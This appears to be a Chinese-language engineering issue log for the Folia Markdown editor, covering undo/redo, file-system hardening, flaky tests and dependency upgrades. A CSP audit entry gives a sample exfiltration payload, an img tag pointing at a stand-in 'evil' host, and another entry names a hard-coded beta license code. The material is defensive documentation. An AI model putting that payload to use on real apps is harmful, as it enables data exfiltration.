- **需求:** 外部用户报告编辑误改后找不到撤销入口——编辑器工具栏配置为空（`toolbar: []`）、无自定义「编辑」菜单，普通用户不知道 ⌘Z / ⌘⇧Z 快捷键。建议在顶栏或菜单增加「撤销」「重做」并标注快捷键（macOS ⌘Z / ⌘⇧Z，Windows Ctrl+Z / Ctrl+Y）。
- **方案:** 顶栏文件操作组右侧新增撤销/重做按钮（lucide `Undo2` / `Redo2`），tooltip 按平台标注快捷键（`navigator.platform` 判定，与 main.tsx 同口径）。WYSIWYG 走 Vditor 3.11 统一 Undo 类（`vditor.undo.undo(vditor)`，与内置工具栏/⌘Z 同一路径，运行时形状访问——类型未随 dist 分发）；源码模式走 `@codemirror/commands` 的 `undo`/`redo`（从传递依赖提升为直接依赖，版本 6.11.0 与既装一致）。两个编辑器经统一的 `EditorHistoryApi`（`onHistoryApiChange` 上报，null 表示无活动编辑器）桥接到 AppLayout → Toolbar；无编辑器（只读 docx / HTML 演示态）或编辑禁用时按钮 disabled。按钮 `onMouseDown preventDefault` 不抢 contenteditable 焦点，保持与快捷键路径一致的选区行为。
- **不覆盖（Part B，见 ISS-231）:** 切换标签/外部修改重载后的撤销历史保留属结构性改造（`WysiwygEditorPane key={activeTabId}` 卸载重建实例），独立登记。
- **验证:** 新增 `shortcutLabels.test.ts`（3）、`Toolbar.test.tsx`（4，平台固定 MacIntel/Win32 防 CI 漂移）、`EditorPane.test.tsx` 桥接用例（2）、`WysiwygEditorPane.test.tsx` 桥接用例（2，含切标签重建时旧报 null/新上报）。全量 vitest 81 文件 859/859；typecheck / lint / 生产构建 / cargo check 通过。e2e layout-behavior 全量 56 项 43 通过 / 14 失败，失败集与 main 文档化基线一致——「toolbar toggles source mode without showing Word preview」已在 pristine main 单跑核证为既有失败（同用例同断言位置）；「toolbar hides the app name」的分组列表断言随新增「编辑操作」分组更新后通过。Chromium 真浏览器功能验证（vite dev）：WYSIWYG 与源码两模式 打字→工具栏撤销→内容消失→工具栏重做→内容恢复 全通过，撤销点击后焦点保持在编辑器内（mousedown preventDefault 生效）；欢迎页/无编辑器态按钮置灰。WKWebView（etv）真机手测未跑。
- **状态:** 2026-10-19 [PR #188](https://github.com/cat-xierluo/Folia/pull/188) squash 合入 `main`，合并提交 `c79e55f5d67fbb1b049f391a30245b5aacb01350`，CI 三项全绿。Issue #186 保持开放：Part B（跨标签撤销历史）见 ISS-231。已随 v0.8.3 发布（2026-10-20）；待报告者升级到 v0.8.3 试用后再关闭。

#### 🔧 ISS-231 撤销历史跨标签保留（Issue #186 Part B；2026-10-19 分拆登记，暂不排期）

- **需求:** 用户建议兜底——切换标签、重载或自动保存后撤销历史不被清空，至少能回退到本次打开时的状态。
- **现状:** `WysiwygEditorPane` 以 `key={activeTabId}` 挂载（ISS-179/DEC-147 为隔离旧实例晚初始化写入引入），切标签即卸载重建 Vditor 实例，撤销历史结构性清空；PR #233 按标签重建源码编辑器并在本窗口内保留各自的历史。所见即所得编辑器的跨标签历史仍待评估。macOS 原生「编辑→撤销」走 WKWebView 的 DOM 原生 undo manager，不驱动 Vditor 栈，不能作为兜底。
- **方向（待排期）:** 常驻隐藏的每标签编辑器实例或序列化历史栈迁移；须与 DEC-147 的按标签隔离挂载动机、多标签内存占用一起权衡，属架构项，不在 ISS-228 顺带处理。
- **状态:** 已登记待排期。

#### ✅ ISS-220 固定大纲宽度可调节 + 「总是固定大纲」双入口（原 #166，maintainer 承接 PR #171，2026-09-19 squash merge 40631c5；review REQUEST_CHANGES 双入口拍板→承接整合，改号 ISS-220/DEC-145、拆出版本号切版提交；CI 三绿 + maintainer 本地 vitest 失败集合与 main 逐条一致 + TOC e2e 子集 7/7；WKWebView 真机拖拽手感 NOT_VERIFIED 移交，详见 DEC-145）

- **需求:** 用户反馈①固定态大纲左栏固定 260px 不可调；②希望「总是固定大纲」有设置页入口。maintainer 拍板：面板内开关保留，与设置页开关双入口并存（撤回原 PR 的「面板内开关移除」，理由见 DEC-145）。
- **实现（maint/166 承接）:** 固定态右缘新增 `.toc-resizer` 拖拽手柄（复用右侧预览 resizer 模式，`--toc-width` 变量驱动，200px~min(480px, 40%)，双击复位 260px，`resizingPanel` 判别联合独立高亮）；「设置 → 外观」新增同名 toggle（三语言 label/desc）；面板内 `floating-toc-preference` 按钮保留，两处读写同一 `tocAlwaysPinned`，schema 零改动。关闭语义调整：设置页关闭只解除偏好驱动固定、手工固定不受影响（否决原 PR 的「设置页关闭→强制清除会话固定」effect——与面板入口关闭路径语义/时序冲突，见 DEC-145）。原 PR 的 v0.8.1 版本号切版提交拆出，0.8.1 由维护者统一切版。
- **验证:** 承接 PR 实跑（typecheck / lint / vitest / CI 三绿）；e2e 调整三用例（面板内按钮断言恢复、设置页开关流程 + 拖拽/双击复位、「设置页关闭保留手工固定」语义锁定）。桌面端真机（WKWebView）拖拽手感 NOT_VERIFIED，移交用户。

#### ✅ ISS-201 fs 插件彻底收口：持久 IO 全部走自定义命令（已 PR #159,2026-08-29 squash merge 980993f;真机回归 NOT_VERIFIED 移交用户）

- **背景:** ISS-197（PR #135）以 deny-only scope 补位，但插件面仍保留 `fs:allow-read/write-*`。「allow 空 = 放行一切」的根因在 ACL 模型本身，敏感目录之外的任意路径读写依旧不受约束。
- **路径:** fileService（`saveFileAs` 二次写入）、wordExportService（writeFile）、wechatPreviewService（writeTextFile/save+readTextFile）、htmlPresentationService（readLocalResource）四处调用面改走受控 Rust 命令（扩展名白名单 + 黑名单复用），然后从 capabilities 删除 4 条 fs allow-*。
- **注意:** 迁移前后须真机回归全部涉盘流程（NOT_VERIFIED 清单见 CHANGELOG ISS-197 条目）。
- **收口（2026-08-29）:** Rust 新增 write_binary_export（.docx 白名单+denied-root+独立 MAX_EXPORT_BYTES=200MB,与资产上限分离防「升级后导不出」回归）与 read_presentation_resource（独立 PRESENTATION_RESOURCE_EXTENSIONS 白名单覆盖图片/JS/CSS/视频/音频/字体——review MAJOR-1:复用图片白名单会让演示页非图片资源全部静默失效）;前端 5 调用面切换;capabilities 删除 fs 插件全部权限,契约测试锚定「插件面零残留」;word 导出链贯穿 docPath 上下文,相对图片解析为绝对路径（review MAJOR-2,%20 解码与 htmlPresentationService 同语义）;导出失败接 notifyIoError 三语言提示（review MAJOR-3:此前 catch 只有 console.error,用户零感知）。review MINOR 登记:①write_binary_export 的 Vec<u8> JSON 序列化 IPC 内存峰值（与 read 侧 tauri::ipc::Response 优化不对称,后续用 Request/ResponseBody 收敛）;②PRESENTATION_RESOURCE_EXTENSIONS 无直接 Rust 单测（经 e2e/手测覆盖）。**NOT_VERIFIED（真机,移交用户）:** Word 导出（含 >20MB 图文文档）、微信导出、另存为、HTML 演示本地资源（重点 JS/CSS/视频内联）、Word 导出内嵌本地图片。

#### ✅ ISS-214 测试套件并发 flaky——CI 假红根源（已 PR #160,2026-08-30 squash merge 154b0bb;reviewer-160b 独立复核 APPROVE,决定性细节:mock 工厂须返回 hoisted 单例对象而非工厂内新建 vi.fn,否则 reset 后拿全新未 primed fn 复现同类 flaky;同款模式 4 文件按「再现再修」;MINOR 死参数不收)

- **现象:** 全量满并发偶发随机失败(AppLayoutSourceEditor / AppLayoutSystemOpenSource / WechatPreviewPane / AppearanceSection / imageAssetPersistenceService 等,每轮集合不同);CI 假红一轮(#159)。
- **根因定位:** imageAssetPersistenceService.test.ts 用 per-test `vi.doMock` + `afterEach vi.resetModules()`——多文件共享 worker 时,该组合偶发让被测函数内动态 `import('@tauri-apps/api/core')` 命中**未 mock 的原始模块**(Tauri IPC 空跑),invoke 计 0 次。
- **修复:** 顶层 `vi.mock`(hoisted 单例 coreInvokeMock)+ `useInvokeMock()` 每用例显式 mockReset,mock 注册与模块加载解耦。
- **验证:** 复现组合(AutoReload+persist 同跑)20 轮 18/20 → 20/20;全量 797/797 ×6 稳定绿。
- **备注:** 其余 flaky 文件(如 WechatPreviewPane 等)若再现,按同模式排查(mock 时序/共享 worker 污染)。

#### ✅ ISS-215 write_binary_export IPC 序列化内存峰值（已 PR #161,2026-08-30 squash merge f0909c1;真机大 docx 导出 NOT_VERIFIED 移交）

- **发现:** write_binary_export 的 bytes 走 Vec<u8> JSON 数字数组序列化,大 docx（200MB 级）导出有数倍内存峰值,与 read 侧已用 tauri::ipc::Response 的优化不对称。
- **建议:** 改用 tauri::ipc::Request/ResponseBody 收敛;顺带为 PRESENTATION_RESOURCE_EXTENSIONS 补直接 Rust 单测（review MINOR-2）。
- **实现（2026-08-29,闲时工兵 zcode-idle）:** 命令签名改 `fn write_binary_export(request: tauri::ipc::Request)`——字节经 `InvokeBody::Raw` 原样直达（前端 `invoke(cmd, new Uint8Array(buffer))`,@tauri-apps/api 2.11 InvokeArgs 原生支持二进制 body）;路径经自定义 header `x-folia-export-path` 携带（前端 encodeURIComponent 保证 ASCII,Rust `percent-decode` + UTF-8 校验还原,percent-encoding 由 reqwest 传递依赖提升为直接依赖,零新增下载）。校验链抽为可单测纯函数 `write_export_bytes`（.docx 白名单 + denied-root + 200MB 上限零变化）;Request 薄壳（headers/body 匹配）不可单测,归真机验证。MINOR-2 落地:`presentation_resource_whitelist_is_anchored_and_mime_covered` 锚定 28 扩展 + mime 全映射 + 大小写折叠 + 白名单外 fail-closed。验证:cargo test 59/59（含新增 decode_export_path_header 中文路径 round-trip/非法 UTF-8 拒绝）、前端 797/797、typecheck/lint 零错误。**NOT_VERIFIED（真机,移交用户）:** 大 docx 真实导出内存峰值与成功率、raw invoke 在 WKWebView 的 fetch-IPC 路径实跑。

#### ✅ ISS-213 release.yml 的 rust-cache workdir 同款失效（已 PR #162,2026-08-30 squash merge 1795514;reviewer-batch 上游核实 action.yml 已完全移除 workdir 输入;运行时缓存 key 恢复 NOT_VERIFIED 留待下次 tag push 观察）

- **发现:** release.yml:40-42 的 `Swatinem/rust-cache@v2` 仍用已废弃的 `workdir` 输入,同 ci.yml MAJOR-1——缓存 key 退化为空串哈希、路径错位,release 构建每次全量冷编译拖慢发版。
- **建议:** 改 `workspaces: src-tauri`,与 ci.yml 修复同构。
- **修复交付(2026-08-30,zcode-idle worker):** workdir→workspaces 单点同构修复;YAML 语法/单处 rust-cache/与 ci.yml 输入逐字一致断言通过;workflows 目录 workdir 零残留。运行时缓存 key 恢复需真实 release run(tag push)——NOT_VERIFIED 留下次发版观察。

#### ✅ ISS-216 古典配色内测解锁 + 自定义槽位回收（已 PR #164,2026-08-30 squash merge 8a35d68;reviewer-164 APPROVE 3 MINOR 全落地）

- **需求:** ①古典(builtin:classic)改内测专属——设置页未激活锁卡(点击跳授权),运行时守卫回退 light;②自定义槽位回收:主题 8→3,Word/HTML 导出 8→6。
- **实现:** AppearanceSection 锁卡分支(复用 --locked 形态)+ AppLayout themePreset useMemo license 守卫 + licenseService YWXLAW 常量 + 三语言 i18n + 测试链修复(原 AppearanceSection 测试原地突变 DEFAULT_LICENSE_STATE 单例泄漏,改走 activateBetaLicenseCode 真实链)。798/798 + e2e 适配(古典锁卡跳过逐套切换/锁定卡计数 2)。reviewer-164 审查中。

#### ⏸ ISS-202 CSP 收紧评估：摘 unsafe-eval + img-src 外泄通道收敛（试验完成已 PR #163 合并 f170f27;结论:unsafe-eval 暂缓摘除〔echarts xlsx 链裸 Function〕,摘除前置另行立卡;img-src 收敛等产品口径——本卡保持挂起至用户决策）

- **发现:** `tauri.conf.json:31` script-src 同时含 `'unsafe-eval' 'unsafe-inline'`，CSP 对 XSS 失去第二道拦截价值，DOMPurify 白名单成为唯一防线；`img-src http: https:` 是现成数据外泄通道（`<img src="https://evil/?d=...">` 绕过 `connect-src 'self'`）。img-src 的放开是 ISS-110/ISS-178 有意为之（外部图床图片加载），需产品层面权衡。
- **建议:** 排查 Vditor/KaTeX/Mermaid 对 eval 的真实依赖逐项灰度摘除；保留并测试锚定 `connect-src 'self'`。
- **试验结论（2026-08-30,PR #163）:** 预研低估一处——echarts 的 `new Function` **不是死分支**:xlsx 依赖链上有裸 `Function("'use strict';return (…)")`,且 echarts 经 `.language-echarts` → `V.chartRender` 显式接线,渲染路径真实可达,摘除会击穿 echarts 图表。Vditor 主库/KaTeX/Mermaid 零 eval 的结论仍成立。**决定:暂缓摘除**,恢复原 CSP;契约测试锚定现行状态;摘除前置(替换 echarts xlsx 解析或锁定其内联序列化路径)另行立卡。`img-src http: https:` 仍等产品口径。

#### ✅ ISS-203 TypeScript strict 迁移（已 PR #155,2026-08-29 squash merge e7258f2,详见 [DEC-142](DECISIONS.md)）

- **发现:** `config/tsconfig.app.json` 与 `tsconfig.node.json` 均未开启 `strict`（`noImplicitAny` / `strictNullChecks` 缺省关闭），对以字符串管道为主的项目事故面偏大。
- **建议:** 分两步：先开 `strictNullChecks` 修完编译错，再补齐其余 strict 开关；CI typecheck 已是门槛，一次性收益明显。
- **收口:** 实测生产 96 文件 full strict 零错误,「分两步」不需要,一步到位 `strict: true`。**根因性发现:49 条 strict 错误全部落在测试文件——测试文件此前被 tsconfig.app.json exclude,`npm run typecheck` 从未编译过任何 `*.test.ts(x)`（覆盖面盲区）**。修法：24 个测试文件逐条修类型（未使用 React 导入 12、mock 泛型与 props 漂移、protected rootKey/never 收窄等,语义零改动）；新增 `config/tsconfig.test.json` 接入 `tsc -b` references,typecheck 覆盖生产+测试+构建脚本。顺带:dompurify 3.4.3→3.4.14（audit 清零）、npm `edgesOut` 根因=hermes arborist 8.0.5 缺陷（记 ISS-204 备注）。**review 两轮:初审 NEEDS-FIXES（2 MAJOR:lockfile 未随 package.json 提交致 `npm ci` 装 3.4.3 / DEC-141 撞号改 DEC-142）→ 修复 9842a73 → 复核 APPROVE**。验证 781/781 + lint + typecheck + build + audit 0 + CI 双绿。

#### ✅ ISS-204 依赖升级批次（低风险小版本）（已 PR #156,2026-08-29 squash merge 72f9b5d;vditor 刻意保持 3.11.2〔3.11.3 Lute 拆块算法 breaking,单列评估〕;independent review 复现全部声明,0 MAJOR,2 MINOR 文档口径已补准本卡备注）

- **清单:** vite 8.1→8.2、vitest 4.1.6→4.1.11、@playwright/test & playwright 1.60→1.62、typescript-eslint 8.65→8.68、globals/eslint minor、@tauri-apps/api 2.11.0→2.11.1、vditor 3.11.2→3.11.3、~~dompurify 3.4.3→3.4.14~~（✅ 已于 2026-08-29 随 ISS-203 分支提前完成：audit 报 1 moderate〔IN_PLACE 跨 realm XSS 双公告〕，升级后 `npm audit` 0 vulnerabilities；全量单测回归通过）、docx 9.6.1→9.7.1、mammoth 1.12.1、vitejs/plugin-react 6.1.0。
- **推进（2026-08-29,分支 chore/iss204-deps-upgrade）:** 升级 playwright 1.62.1、tauri api/cli、vitest 4.1.11、docx 9.7.1、mammoth 1.12.2、codemirror 系 4 项、lucide-react 1.35.0（15 个在用图标逐一验证存在）、jsdom 30.0.1（vitest peer `jsdom:*` 兼容,781 回归过）。**vditor 3.11.3 实测 breaking 回退保持 3.11.2**:Lute 多行 SVG 拆块算法变更（8 html-block → 4 html-block + 2 `<p>`）打破 `repairSplitSvgIrPreviews` 相邻兄弟前提,单测红——探针实证后回退,「3.11.3 迁移 + vendored(public/) 资源同步」单列评估。typescript 6→7 跨主版本仍单列;@types/node 26 与本地 node 22 不匹配不动。lockfile 与 package.json 同一提交（吸取 #155 review MAJOR 教训）;lockfile 包级 diff:2 删 3 增 + 46 项版本变更,全部归因 jsdom 29→30 依赖域放宽(undici 7→8 跨 major、@asamakjp/css-color 5→6 等)与 vitest 的 tinyrainbow,无未归因夹带（review MINOR-1 修正:此前表述「仅 jsdom 传递重排」低估变更面）。计数口径:13 处直接依赖变更含 playwright/test+cli 2 项截断在 diff 末尾,标题「11 项」为 vitest+playwright 合并工具链计数（review MINOR-2）。独立 review 复现全部关键声明（vditor 3.11.3 断链点定位到 vditorIrSanitizeService.ts:119 getNextAdjacentIrHtmlNode 的 nextElementSibling 相邻前提）,0 MAJOR 可合。验证:781/781、typecheck/lint/build、audit 0、npm ci dry-run EXIT=0、CI 双绿。
- **备注（2026-08-29 更新）:** ~~`npm audit` 当前无法运行~~已恢复可运行。根因查明：全局 npm 位于 `~/.hermes/node`（npm 10.9.8 自带 @npmcli/arborist 8.0.5），其 `#loadPeerSet` 存在 `Cannot read properties of null (reading 'edgesOut')` 缺陷，`rm -rf node_modules && npm ci` 无法绕过；改用 `/opt/homebrew/bin/npm`（或 nvm node）一切正常。后续 npm install/audit 一律用 homebrew npm。

#### ✅ ISS-212 Rust cargo test 纳入 CI 门槛（已 PR #157,2026-08-29 squash merge ea192ca;review 1 MAJOR〔rust-cache workdir→workspaces 缓存失效,实证 key 从空串哈希 da39a3ee 恢复为真实 lockfile 哈希 28e5d0b5〕已修,MINOR-3 --locked 同批落地;ubuntu 53/macOS 54 计数口径补准,1 个从未跑过的 cfg 测试被 CI 首次激活;release.yml 同款失效另立 ISS-213）

- **发现:** CI 只跑前端(typecheck/lint/test + playwright e2e),src-tauri 的 Rust 侧测试无 CI 门槛,lib.rs 安全校验逻辑回归不可见。注:计数按平台不同——ubuntu 53 / macOS 54(源码 55 个 #[test],2 个 macOS 专属 cfg 掉;lib.rs 末段 1 个 #[cfg(not(macos))] 测试因 CI 缺失此前从未在任何机器跑过,本 PR 顺带激活)。
- **建议:** CI 增加 cargo test job（可复用 ISS-179 Phase 4 已有的 Rust 构建缓存模式）。

#### ✅ ISS-210 autosave 不落盘 pending 图片（已 PR #158,2026-08-29 squash merge 7f97177;autosave tick 前接入 persistPendingImageAssets + blob 替换,与 handleSave 同语义;ISS-209 reloading 守卫保持前置;review 双 reviewer 独立变异验证 APPROVE——初版集成测试假绿被 reviewer-158 抓出后重写为真测试）

- **发现:** autosave effect 直接 `saveFile(file)`,未调用 persistPendingImageAssets。开启 autosave 时含 blob: 引用的脏文档以死链 content 写盘,直到手动保存才修复。
- **建议:** autosave 路径接入与 handleSave 相同的 persistPendingImageAssets 流程(注意与 ISS-209 reloading 守卫的交互)。

#### ✅ ISS-211 persisted 资产跨文档重插路径（已 PR #158,2026-08-29 squash merge 7f97177;MediaInsertionOptions.docPath + deriveDocBaseName 重算;persist 过滤增 persisted 相对路径锚点补写分支——reviewer-133 跨 PR 发现的隐性死链 MAJOR 一并闭环;观察项:persisted 分支字符串匹配理论上可覆盖手工同名相对路径,窗口极窄不阻塞）

- **发现:** registerPending 按 hash 去重返回已有资产(state 可能为 persisted);insertForMarkdown 无条件写出 `./.assets/name.png`,registerImageAsset 的 docBaseName='' 无调用方填充（mediaInsertionService.ts:54）。
- **建议:** 跨文档插入时按新文档重算相对路径或强制走重新落盘。

### 已接受的风险（不追踪）

- `licenseService.ts` 内测授权码硬编码于随发行版分发的 JS bundle（`YWXLAW` 明文可提取、license state 可离线伪造）。本地内测场景下接受的权衡；若未来商业化需换签名码（public key 校验）。

---

#### ✅ ISS-198 sessionStore 持久化无预算控制 → localStorage 配额静默失效（已 PR #148，2026-08-28 squash merge 2258c3c；docxHtml 剥离 + 2MB 预算降级 + lastSavedContent 清空 + StatusBar 失败提示 + 修复既有测试假绿；review 迟到,以 diff 逐文件复核 + CI 双绿决策合并)

- **发现:** `src/services/sessionStore.ts` 只对 `content > 256KB` 做降级清空；`docxHtml`（中型 docx 转出的 HTML 可达数百 KB~数 MB）与 `lastSavedContent` 不设限双份存储。每次 800ms 防抖 `JSON.stringify(session)` 触发 QuotaExceededError 后被 catch 静默吞掉。
- **影响:** 打开中等体积 docx 或积累多个大文档后，所有 tab 的草稿恢复 / 最近文件无声失效，用户无感知直到丢内容。
- **建议:** toPersisted 对 `docxHtml` 一律剥离（重启可重转）；超预算时从最大 tab 起剥 content；失败时发诊断事件提示。另评估「打开 docx 即将其挂为只读预览」的产品口径。

#### ✅ ISS-205 多行 HTML 块（div align 等）在 IR 编辑器被 Lute 按空行拆块 → 对齐丢失 + 空节点浅色条（已 PR #137，2026-08-27 squash merge 09745ad，Issue #136 随关；CI 双绿 + 756 单测 + 真机四项验证；顺带修复 marker 保存改写的数据损坏缺陷）

- **发现:** 用户报《260826 民事起诉状》落款 `<div align="right">…</div>`（标签与内容间有空行，合法 CommonMark 写法）在 Folia 编辑器不右对齐，且所有含 HTML 的文件出现「更浅颜色背景」横条。2026-08-27 Playwright + Lute 双路实证根因：Vditor `mode: 'ir'` 的内核 Lute 在生成 IR DOM 时**按空行把一个 HTML block 拆成多个独立 `[data-type="html-block"]` 节点**（同 ISS-63 已知行为，`repairSplitSvgIrPreviews` 只对 `<svg>` 做了重组）。拆块后开/闭标签成为孤立空节点，中间段落升为编辑器顶层直接子元素——脱离任何 div 祖先链，`align` 自然失效。
- **影响:** 编辑视图中落款/居中标题等靠 HTML 包裹实现的对齐全失效；每个被拆空的 html-block 节点渲染为 27px 高（`.vditor-ir__preview { min-height:27px }`）、底色 `--surface`（oklch(99% 0.005 80)，比纸面主背景更浅）的全宽空条——即用户看到的「浅色背景」。预览/导出路径不受影响：Lute `MarkdownStr` 连续 HTML 输出嵌套完整（`<div align="right"><p>具状人…</p></div>`），DOMPurify 白名单含 `align`。
- **对照:** Typora 类编辑器把整段 raw HTML 合并解析为单个渲染块，故无此现象；GitHub 渲染同样正常（连续 HTML 流）。
- **建议:** 方向 A——在 vditorIrSanitizeService 增加 div/section 等通用「拆散组重组」逻辑（仿 SVG 方案但需解决中间段落可编辑性问题，SVG 式隐藏片段会把正文藏掉，可能需要仅隐藏孤立开/闭标签节点的 preview 条而非合并）；方向 B——先做 CSS 止血：空内容的 html-block preview 不再撑 27px 浅色条（`display:none` 或 min-height:0），对齐问题另行评估。修复涉及编辑核心行为，走 Issue → PR → 真机回归（含 SVG 场景不回归）。
- **证据:** 临时 e2e spec 实测（已删，结论记录于此）：3 个 html-block 节点、markers 序列化为 `<div align="right"></div>` 与空串、段落祖先链均为 `P`（顶层）、textAlign start；三段真实源文件 Lute 转换输出见上方「预览路径不受影响」。

#### ✅ ISS-207 `<div style="text-align:…">` 包裹块拆散后对齐不恢复（已 PR #141，2026-08-27 squash merge 87d74d4，Issue #140 随关；单测 +3 / e2e +1 / 真机双写法验证）

- **发现:** ISS-205 review（M3,APPROVE）指出 `style="text-align:…"` 写法与 `align` 属性写法同被 Lute 拆块，但开标签只解析 `align`，style 变体的对齐不恢复（横条隐藏已生效）。GitHub/Typora 均正常渲染该写法。
- **建议:** `repairSplitWrapperHtmlIrPreviews` 在 `ALIGN_ATTR_RE` 未命中时回退解析 style 内 `text-align`，映射既有 `folia-html-align-*` class，机制零改动。验收见 Issue #140。

#### ✅ ISS-206 asset 协议 scope 仅 $HOME → 非 HOME 目录文档的本地图全部「图片数据损坏」（已 PR #142，2026-08-27 squash merge be69205，Issue #138 随关；采方案 2 受控 data URL 通路：Rust 命令 read_media_as_data_url 四层约束 + 前端缓存/in-flight 去重重写；Rust 44/44 + TS 764/764 + 真机三写法大图渲染验证）

- **发现:** 2026-08-27 真机实证：`![img](/tmp/sample.png)` 等指向 `$HOME` 之外的本地图片全部显示「图片数据损坏」占位，与空格/%20 编码无关。dev 日志直接报 `[tauri::protocol::asset][ERROR] asset protocol not configured to allow the path`。
- **根因:** `tauri.conf.json` assetProtocol scope 仅有 `$HOME/**/*`；/tmp、外置卷等一律被 Tauri 拒绝。相对路径文档放在非 HOME 目录同样命中（解析后仍落在受限路径）。main 与 fix 分支行为一致，存量限制非回归。
- **候选:** 方向推荐「受控 Rust 命令读字节转 data URI」（复用 isSensitivePath 守卫 + 扩展名白名单），与 ISS-201 fs 收口同向；或 scope 扩容（/private/tmp 等逐项）+ 文档引导。详见 Issue #138。

#### ✅ ISS-208 图片诊断 banner 陈旧聚合——加载成功后旧错误不清除（已 PR #147，2026-08-28 squash merge 3c54772，Issue #146 随关；对称 load 监听 + WeakMap 主查找双索引；过程中两个单测假绿真 bug 被 review M2 与真机复测先后抓出并收口；真机全链路判定通过）


### 已归档完成项（ISS-087 撤销 / ISS-132~140 核实归档，2026-08-14）

> 以下条目原列于「待处理」区，2026-08-14 经代码核实清理。CHANGELOG 未单独标注这些 ISS 编号，实际改动散落在对应 PR/commit（#85 / #95 等）中。

#### ❌ ISS-087 商业化法律合规评估与内测模式（撤销）

- **状态:** 撤销（2026-08-14）。
- **撤销原因:** 用户确认长期采用本地内测码（`ywxlaw`）授权方式，不引入商业化，该法律合规评估不再需要。「当前版本 UI 不出现购买 / 订阅 / Pro / 会员等误导性表达」的要求由既有减法决策保障，无需独立追踪。

#### ✅ ISS-132 v0.3.18 生产构建源码模式触发主界面白屏（发布回归）

- **状态:** 已完成。
- **核实证据:** `config/vite.config.ts` 新增 `base: './'`（Tauri 嵌入式 WebView 稳定加载 `./assets/...` 相对资源）；CodeMirror 按 `editor-core-vendor` / `editor-language-vendor` / `editor-ui-vendor` 明确分组并移除 `maxSize` 任意切分，修复源码模式 `TypeError: Class extends value undefined` 清空 React 根。`src/build/viteConfig.test.ts` 补相对资源路径 + CodeMirror vendor 回归；`npm run tauri:build:local` 成功生成 `.app` / `.dmg`，`npm test` / `lint` / `test:e2e` / `git diff --check` 通过。

#### ✅ ISS-133 状态栏路径双击复制到剪贴板

- **状态:** 已完成。
- **核实证据:** `src/components/StatusBar.tsx:109` 已有 `onDoubleClick={canCopy ? handleCopy : undefined}`，经 `clipboardService.writeText(filePath)` 写剪贴板（行 74），`data-copy-state` 复制反馈（行 108 / 153-155），未打开文件时不绑定复制。随 PR #85 / #95 落地。

#### ✅ ISS-134 设置页首次打开仍出现一次闪烁

- **状态:** 已完成（被后续 ISS 取代）。
- **核实证据:** 由 CHANGELOG 记录的 ISS-180（v0.6.0 / v0.6.1：双层 Suspense 改静态导入 + Cmd+, 改 `preload().then(setSettingsVisible(true))`）+ ISS-185（v0.6.2：栏目切换 deferred section 保留旧内容、首帧非 fallback）共同解决。

#### ✅ ISS-135 关于页微信二维码过高导致与 GitHub 区域未对齐

- **状态:** 已完成。
- **核实证据:** `src/styles/app.css:3597` `.about-author-body` 已改 `display: grid; grid-template-columns: minmax(0,1fr) 104px; gap: 20px;`，grid 布局使左右两列顶部基线对齐；`.about-wechat-block`（行 3608）`flex-direction: column` + `align-items: center`。原横向 flex 导致的二维码高位错位已消除。

#### ✅ ISS-136 阅读字体调整后预览区不实时更新

- **状态:** 已完成（实现方式与原计划不同；实时观感待真机确认）。
- **核实证据:** 未采用原计划的 CSS 变量 `--folia-font-*` 方案；改为 `src/components/EditorPane.tsx` 通过 `useSettings()` 响应式读取 `editorFontFamily`（行 32-34），作为 useMemo 依赖（行 63 `[editorFontFamily, settings.editorFontSize, ...]`）驱动 CodeMirror 配置重算 + `fontFamily` 注入（行 50 / 54 / 57）。代码层面字体切换实时生效。
- **待补:** 「100ms 内可见且不闪白」的实时观感须 `tauri dev` + Playwright 真机确认，与 ISS-190 / 191 / 192 一并验证；若发现问题再开新任务。

#### ✅ ISS-137 快捷键独立页改为功能级 hover 提示

- **状态:** 已完成（统一 hover 提示视为可选增强不再追踪）。
- **核实证据:** `src/components/settings/ShortcutsSection.tsx` 已删除，`src/components/settings/` 目录无残留，全仓无 `Shortcuts` 引用，产品意图（去掉独立快捷键页）已达成。原计划的 `shortcutRegistry` + `<ShortcutHint>` 统一 hover 提示未实现，经用户确认视为可选增强不再追踪。

#### ✅ ISS-138 空状态展示最近打开文件

- **状态:** 已完成。
- **核实证据:** `src/components/RecentFilesPage.tsx`（+ `.test.tsx`）已存在，配合 `sessionReducer` 的 `removeRecentFile` / `clearRecentFiles`（ISS-167）与首页溢出处理（ISS-183）构成完整最近文件首页。用户已拍板，不再是「待确认」。

#### ✅ ISS-139 补 CONTRIBUTING.md 标准化贡献流程

- **状态:** 已完成（2026-06-05，commit `b15a623`）。
- **核实证据:** 仓库已有 `CONTRIBUTING.md` + `.github/PULL_REQUEST_TEMPLATE.md` + README「贡献」链入；覆盖必读文档 / 必跑验证 / PR 流程 / 明确禁止项 / AI Agent 专项 / 失败阻塞六块。

#### ✅ ISS-140 外部 PR 低风险合并评估

- **状态:** 已完成。
- **核实证据:** 已评估 PR #21 ~ #26 并给结论（#22 摘意图在主线重做、#23 / #26 走关闭或要求拆小 PR、#21 / #24 / #25 维持关闭），作为后续同类 PR 判断依据；已通过 `git merge-tree` / `git diff --check` 校验无冲突与空白错误。

### 已归档完成项（ISS-141 ~ ISS-192，2026-08-14 从 CHANGELOG 重建）

> ⚠️ **2026-08-14 数据恢复说明**：本区 ISS-141 ~ ISS-192 条目因一次 `git stash pop` 误操作覆盖丢失（local 文件，git 无历史备份）。以下已从 CHANGELOG.md（权威变更记录）重建——ISS 编号 / 版本 / PR / 状态 / 问题摘要可追溯；优先级与类型字段未在 CHANGELOG 标注，故省略以避免编造。CHANGELOG 未出现的 ISS 编号（ISS-141~154、156~158、175、177、184、188、189）未重建（无源可溯）。完整实现/验证细节见 CHANGELOG 对应版本段与各 PR。

#### ✅ ISS-155 HTML 阅读预览 / Markdown 预览统一为 Vditor WYSIWYG 一体化（v0.3.22 / DEC-085）

- **状态:** 已完成（已合并）。
- **问题摘要:** HTML 阅读预览与普通 Markdown 预览是两套独立模式，含状态机、toolbar 切换按钮与结构化表格编辑器，心智负担重。统一为 Vditor WYSIWYG（`mode: 'ir'`），简单表格可编辑，复杂表格（rowspan/colspan）锁定 `contenteditable=false` + `data-folia-locked=table` 并由输入回调自动恢复源码；删除 `htmlReadingPreference` 状态机与 `HtmlTableEditor` 组件。
- **验证:** 见 CHANGELOG [0.3.22] / DEC-085；新增 `classifyHtmlTableBlocks` 5 个单元测试。

#### ✅ ISS-159 超长 Markdown 文件打开白屏与编辑卡顿（v0.3.22 / v0.4.0 / DEC-091）

- **状态:** 已完成（已合并）。
